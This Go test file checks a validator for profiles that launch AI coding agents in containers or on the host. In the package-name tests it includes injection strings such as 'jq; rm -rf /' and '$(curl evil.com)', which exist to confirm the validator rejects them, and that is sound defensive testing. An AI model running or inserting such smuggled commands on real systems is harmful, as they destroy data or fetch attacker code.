package profile

import (
	"strings"
	"testing"

	"gopkg.in/yaml.v3"
)

func TestValidate(t *testing.T) {
	tests := []struct {
		name    string
		profile Profile
		wantErr string
	}{
		{
			name: "valid docker + claude",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
			},
		},
		{
			name: "valid host + shell with worktree",
			profile: Profile{
				Worktree:    &WorktreeConfig{Base: "origin/main"},
				Environment: EnvironmentHost,
				Launch:      LaunchShell,
			},
		},
		{
			name: "valid docker + codex",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchCodex,
			},
		},
		{
			name: "valid host + codex",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchCodex,
			},
		},
		{
			name: "valid docker + cursor",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchCursor,
			},
		},
		{
			name: "valid host + cursor",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchCursor,
			},
		},
		{
			name: "valid docker + antigravity",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchAntigravity,
			},
		},
		{
			name: "valid host + antigravity",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchAntigravity,
			},
		},
		{
			name: "missing environment",
			profile: Profile{
				Launch: LaunchClaude,
			},
			wantErr: "environment is required",
		},
		{
			name: "missing launch",
			profile: Profile{
				Environment: EnvironmentContainer,
			},
			wantErr: "launch is required",
		},
		{
			name: "unknown environment",
			profile: Profile{
				Environment: "kubernetes",
				Launch:      LaunchClaude,
			},
			wantErr: "unknown environment",
		},
		{
			name: "unknown launch mode",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      "tmux",
			},
			wantErr: "unknown launch mode",
		},
		{
			name: "valid docker with custom dockerfile",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Dockerfile:  "docker/Dockerfile.custom",
			},
		},
		{
			name: "dockerfile with non-docker environment",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchShell,
				Dockerfile:  "docker/Dockerfile.custom",
			},
			wantErr: "dockerfile is only valid with environment: container",
		},
		{
			name: "valid container + claude + os debian12",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				OS:          OSDebian12,
			},
		},
		{
			name: "valid container + claude + os ubi9",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				OS:          OSUBI9,
			},
		},
		{
			name: "valid container + claude + os ubi10",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				OS:          OSUBI10,
			},
		},
		{
			name: "valid container + claude + os debian13",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				OS:          OSDebian13,
			},
		},
		{
			name: "valid container + claude + os ubuntu2604",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				OS:          OSUbuntu2604,
			},
		},
		{
			name: "unknown os value",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				OS:          "centos7",
			},
			wantErr: "unknown os",
		},
		{
			name: "os with host environment",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchShell,
				OS:          OSUBI9,
			},
			wantErr: "os is only valid with environment: container",
		},
		{
			name: "os and dockerfile mutually exclusive",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				OS:          OSUBI10,
				Dockerfile:  "custom/Dockerfile",
			},
			wantErr: "os and dockerfile are mutually exclusive",
		},
		{
			name: "dockerfile without os is valid",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Dockerfile:  "custom/Dockerfile",
			},
		},
		{
			name: "valid container + image",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Image:       "my-image:latest",
			},
		},
		{
			name: "image with host environment",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchShell,
				Image:       "my-image:latest",
			},
			wantErr: "image is only valid with environment: container",
		},
		{
			name: "image and os coexist (image takes priority)",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Image:       "my-image:latest",
				OS:          OSDebian12,
			},
		},
		{
			name: "image and dockerfile coexist (image takes priority)",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Image:       "my-image:latest",
				Dockerfile:  "custom/Dockerfile",
			},
		},
		{
			name: "valid container + skip_mise_install",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentContainer, Launch: LaunchClaude, SkipMiseInstall: &v}
			}(),
		},
		{
			name: "skip_mise_install with host environment",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentHost, Launch: LaunchShell, SkipMiseInstall: &v}
			}(),
			wantErr: "mise_install/skip_mise_install is only valid with environment: container",
		},
		{
			name: "valid container + mise_install false",
			profile: func() Profile {
				v := false
				return Profile{Environment: EnvironmentContainer, Launch: LaunchClaude, MiseInstall: &v}
			}(),
		},
		{
			name: "mise_install false with host environment",
			profile: func() Profile {
				v := false
				return Profile{Environment: EnvironmentHost, Launch: LaunchShell, MiseInstall: &v}
			}(),
			wantErr: "mise_install/skip_mise_install is only valid with environment: container",
		},
		{
			name: "mise_install and skip_mise_install conflict",
			profile: func() Profile {
				t, f := true, false
				return Profile{Environment: EnvironmentContainer, Launch: LaunchClaude, MiseInstall: &f, SkipMiseInstall: &t}
			}(),
			wantErr: "mise_install and skip_mise_install are mutually exclusive",
		},
		{
			name: "valid container + auto_deps_install",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentContainer, Launch: LaunchClaude, AutoDepsInstall: &v}
			}(),
		},
		{
			name: "auto_deps_install with host environment",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentHost, Launch: LaunchShell, AutoDepsInstall: &v}
			}(),
			wantErr: "auto_deps_install is only valid with environment: container",
		},
		{
			name: "valid container + ssh_agent_forwarding",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentContainer, Launch: LaunchClaude, SSHAgentForwarding: &v}
			}(),
		},
		{
			name: "ssh_agent_forwarding with host environment",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentHost, Launch: LaunchShell, SSHAgentForwarding: &v}
			}(),
			wantErr: "ssh_agent_forwarding is only valid with environment: container",
		},
		{
			name: "valid container + mount_container_sock",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentContainer, Launch: LaunchClaude, MountContainerSock: &v}
			}(),
		},
		{
			name: "gh_token with host environment",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentHost, Launch: LaunchShell, GhToken: &v}
			}(),
			wantErr: "gh_token is only valid with environment: container",
		},
		{
			name: "gh_token and mount_gh mutually exclusive",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentContainer, Launch: LaunchClaude, GhToken: &v, MountGH: &v}
			}(),
			wantErr: "mount_gh and gh_token are mutually exclusive",
		},
		{
			name: "mount_container_sock with host environment",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentHost, Launch: LaunchShell, MountContainerSock: &v}
			}(),
			wantErr: "mount_container_sock is only valid with environment: container",
		},
		{
			name: "valid container + mount_zellij",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentContainer, Launch: LaunchClaude, MountZellij: &v}
			}(),
		},
		{
			name: "mount_zellij with host environment",
			profile: func() Profile {
				v := true
				return Profile{Environment: EnvironmentHost, Launch: LaunchShell, MountZellij: &v}
			}(),
			wantErr: "mount_zellij is only valid with environment: container",
		},
		{
			name: "valid container with packages",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Packages:    []string{"jq", "tree"},
			},
		},
		{
			name: "packages with host environment",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchShell,
				Packages:    []string{"jq"},
			},
			wantErr: "packages is only valid with environment: container",
		},
		{
			name: "invalid package name with semicolon",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Packages:    []string{"jq; rm -rf /"},
			},
			wantErr: "invalid package name",
		},
		{
			name: "invalid package name with shell expansion",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Packages:    []string{"$(curl evil.com)"},
			},
			wantErr: "invalid package name",
		},
		{
			name: "invalid package name with spaces",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Packages:    []string{"jq tree"},
			},
			wantErr: "invalid package name",
		},
		{
			name: "valid package with version specifier",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Packages:    []string{"python3-pip", "libssl-dev", "gcc-12"},
			},
		},
		{
			name: "valid RPM package with underscore",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Packages:    []string{"mod_ssl", "python3_devel"},
			},
		},
		{
			name: "valid auth config",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchCodex,
				Auth: &AuthConfig{
					OnLaunch: &OnLaunchAuthConfig{Check: AuthOnLaunchCheckWarn},
					Codex: &CodexAuthConfig{
						LoginMode:        CodexLoginModeDevice,
						CredentialsStore: CodexCredentialsStoreFile,
						SeedFromHost:     AuthSeedFromHostIfMissing,
						PersistAuth:      AuthPersistModeStage,
					},
				},
			},
		},
		{
			name: "invalid auth on_launch check",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchCodex,
				Auth: &AuthConfig{
					OnLaunch: &OnLaunchAuthConfig{Check: "block"},
				},
			},
			wantErr: "unknown auth.on_launch.check",
		},
		{
			name: "invalid codex login mode",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchCodex,
				Auth: &AuthConfig{
					Codex: &CodexAuthConfig{LoginMode: "console"},
				},
			},
			wantErr: "unknown auth.codex.login_mode",
		},
		{
			name: "invalid claude login mode",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Auth: &AuthConfig{
					Claude: &ClaudeAuthConfig{LoginMode: "device"},
				},
			},
			wantErr: "unknown auth.claude.login_mode",
		},
		{
			name: "valid antigravity auth config",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchAntigravity,
				Auth: &AuthConfig{
					Antigravity: &AntigravityAuthConfig{
						LoginMode: AntigravityLoginModeNoBrowser,
					},
				},
			},
		},
		{
			name: "invalid antigravity login mode",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchAntigravity,
				Auth: &AuthConfig{
					Antigravity: &AntigravityAuthConfig{LoginMode: "device"},
				},
			},
			wantErr: "unknown auth.antigravity.login_mode",
		},
		{
			name: "valid build config",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Build: &BuildConfig{
					Include: []BuildInclude{
						{Src: "./certs", Dst: "/usr/local/share/ca-certificates"},
					},
					Env: map[string]string{"FOO": "bar"},
				},
			},
		},
		{
			name: "build with host environment",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchShell,
				Build:       &BuildConfig{},
			},
			wantErr: "build is only valid with environment: container",
		},
		{
			name: "build include missing src",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Build: &BuildConfig{
					Include: []BuildInclude{{Dst: "/home/agent/test"}},
				},
			},
			wantErr: "build.include[0]: src is required",
		},
		{
			name: "build include missing dst",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Build: &BuildConfig{
					Include: []BuildInclude{{Src: "./test"}},
				},
			},
			wantErr: "build.include[0]: dst is required",
		},
		{
			name: "build include non-absolute dst",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Build: &BuildConfig{
					Include: []BuildInclude{{Src: "./test", Dst: "relative/path"}},
				},
			},
			wantErr: "build.include[0]: dst must be an absolute path",
		},
		{
			name: "valid reaper config",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Reaper: &ReaperProfileConfig{
					Timeout:         120,
					ReportRetention: 20,
				},
			},
		},
		{
			name: "reaper with host environment",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchShell,
				Reaper:      &ReaperProfileConfig{Timeout: 60},
			},
			wantErr: "reaper is only valid with environment: container",
		},
		{
			name: "reaper timeout too large",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Reaper:      &ReaperProfileConfig{Timeout: 99999},
			},
			wantErr: "reaper.timeout must be <=",
		},
		{
			name: "reaper negative report retention",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Reaper:      &ReaperProfileConfig{ReportRetention: -1},
			},
			wantErr: "reaper.report-retention must be >= 0",
		},
		{
			name: "valid reaper collect-logs on_failure",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Reaper:      &ReaperProfileConfig{CollectLogs: "on_failure"},
			},
		},
		{
			name: "valid reaper collect-logs always",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Reaper:      &ReaperProfileConfig{CollectLogs: "always"},
			},
		},
		{
			name: "valid reaper collect-logs never",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Reaper:      &ReaperProfileConfig{CollectLogs: "never"},
			},
		},
		{
			name: "invalid reaper collect-logs value",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				Reaper:      &ReaperProfileConfig{CollectLogs: "invalid"},
			},
			wantErr: "reaper.collect-logs must be one of",
		},
		{
			name: "valid build_env with container",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				BuildEnv:    map[string]string{"HTTP_PROXY": "http://proxy:8080"},
			},
		},
		{
			name: "build_env requires container",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchShell,
				BuildEnv:    map[string]string{"HTTP_PROXY": "http://proxy:8080"},
			},
			wantErr: "build_env is only valid with environment: container",
		},
		{
			name: "build_env rejects AW_ prefix",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				BuildEnv:    map[string]string{"AW_TOOL_INSTALL_SCRIPT": "bad"},
			},
			wantErr: "conflicts with reserved AW_* prefix",
		},
		{
			name: "valid ca_cert with container",
			profile: Profile{
				Environment: EnvironmentContainer,
				Launch:      LaunchClaude,
				CACert:      "/path/to/cert.pem",
			},
		},
		{
			name: "ca_cert requires container",
			profile: Profile{
				Environment: EnvironmentHost,
				Launch:      LaunchShell,
				CACert:      "/path/to/cert.pem",
			},
			wantErr: "ca_cert is only valid with environment: container",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := Validate(tt.profile)
			if tt.wantErr == "" {
				if err != nil {
					t.Errorf("Validate() unexpected error: %v", err)
				}
				return
			}
			if err == nil {
				t.Fatalf("Validate() expected error containing %q, got nil", tt.wantErr)
			}
			if !strings.Contains(err.Error(), tt.wantErr) {
				t.Errorf("Validate() error = %q, want containing %q", err.Error(), tt.wantErr)
			}
		})
	}
}

func TestValidateConfig(t *testing.T) {
	tests := []struct {
		name    string
		config  Config
		wantErr string
	}{
		{
			name: "valid config",
			config: Config{
				Default: "test",
				Profiles: map[string]Profile{
					"test": {
						Environment: EnvironmentContainer,
						Launch:      LaunchClaude,
					},
				},
			},
		},
		{
			name: "no profiles",
			config: Config{
				Profiles: map[string]Profile{},
			},
			wantErr: "no profiles defined",
		},
		{
			name: "default profile not found",
			config: Config{
				Default: "nonexistent",
				Profiles: map[string]Profile{
					"test": {
						Environment: EnvironmentContainer,
						Launch:      LaunchClaude,
					},
				},
			},
			wantErr: "default profile \"nonexistent\" not found",
		},
		{
			name: "invalid profile in config",
			config: Config{
				Profiles: map[string]Profile{
					"bad": {
						Environment: "invalid",
						Launch:      LaunchClaude,
					},
				},
			},
			wantErr: "config validation errors",
		},
		{
			name: "no default is ok",
			config: Config{
				Profiles: map[string]Profile{
					"test": {
						Environment: EnvironmentHost,
						Launch:      LaunchShell,
					},
				},
			},
		},
		{
			name: "reserved profile name",
			config: Config{
				Profiles: map[string]Profile{
					"reaper": {
						Environment: EnvironmentContainer,
						Launch:      LaunchClaude,
					},
				},
			},
			wantErr: "name conflicts with aw subcommand",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := ValidateConfig(&tt.config)
			if tt.wantErr == "" {
				if err != nil {
					t.Errorf("ValidateConfig() unexpected error: %v", err)
				}
				return
			}
			if err == nil {
				t.Fatalf("ValidateConfig() expected error containing %q, got nil", tt.wantErr)
			}
			if !strings.Contains(err.Error(), tt.wantErr) {
				t.Errorf("ValidateConfig() error = %q, want containing %q", err.Error(), tt.wantErr)
			}
		})
	}
}

// A config written before the devbox package manager was removed must fail
// loudly. yaml.Unmarshal ignores unknown keys, so dropping the field entirely
// would have silently built a different image.
func TestValidateConfig_RejectsLegacyPackageManager(t *testing.T) {
	tests := []struct {
		name  string
		yaml  string
		valid bool
	}{
		{
			name: "devbox in a profile",
			yaml: `
profiles:
  dev:
    environment: container
    launch: claude
    package_manager: devbox
`,
		},
		{
			name: "devbox in top-level defaults",
			yaml: `
package_manager: devbox
profiles:
  dev:
    environment: container
    launch: claude
`,
		},
		{
			name: "unknown value in a profile",
			yaml: `
profiles:
  dev:
    environment: container
    launch: claude
    package_manager: nix
`,
		},
		{
			name: "apt is still accepted",
			yaml: `
profiles:
  dev:
    environment: container
    launch: claude
    package_manager: apt
`,
			valid: true,
		},
		{
			name: "apt in top-level defaults is still accepted",
			yaml: `
package_manager: apt
profiles:
  dev:
    environment: container
    launch: claude
`,
			valid: true,
		},
		{
			name: "omitted is still accepted",
			yaml: `
profiles:
  dev:
    environment: container
    launch: claude
`,
			valid: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var cfg Config
			if err := yaml.Unmarshal([]byte(tt.yaml), &cfg); err != nil {
				t.Fatalf("unmarshal error: %v", err)
			}
			applied := ApplyDefaults(cfg)
			err := ValidateConfig(&applied)
			if tt.valid {
				if err != nil {
					t.Fatalf("expected config to validate, got: %v", err)
				}
				return
			}
			if err == nil {
				t.Fatal("expected a validation error for a legacy package_manager value")
			}
			if !strings.Contains(err.Error(), "package_manager") {
				t.Errorf("error should name package_manager, got: %v", err)
			}
			if !strings.Contains(err.Error(), "migration-v5") {
				t.Errorf("error should point at the migration guide, got: %v", err)
			}
		})
	}
}

// TestProfileProblems covers #207: problems in other profiles are reported
// line by line and the selected profile is left out.
func TestProfileProblems(t *testing.T) {
	cfg := &Config{Profiles: map[string]Profile{
		"good":   {Environment: EnvironmentContainer, Launch: LaunchClaude, OS: OSDebian12},
		"broken": {Environment: EnvironmentContainer, OS: OSDebian12},
		"build":  {Environment: EnvironmentContainer, Launch: LaunchClaude, OS: OSDebian12},
	}}

	got := ProfileProblems(cfg, "good")
	if len(got) != 2 {
		t.Fatalf("ProfileProblems() = %q, want 2 entries", got)
	}
	if !strings.Contains(got[0], `"broken"`) || !strings.Contains(got[1], `"build"`) {
		t.Errorf("ProfileProblems() = %q, want broken then build", got)
	}

	if got := ProfileProblems(cfg, "broken"); len(got) != 1 {
		t.Errorf("selected profile should be skipped, got %q", got)
	}
}
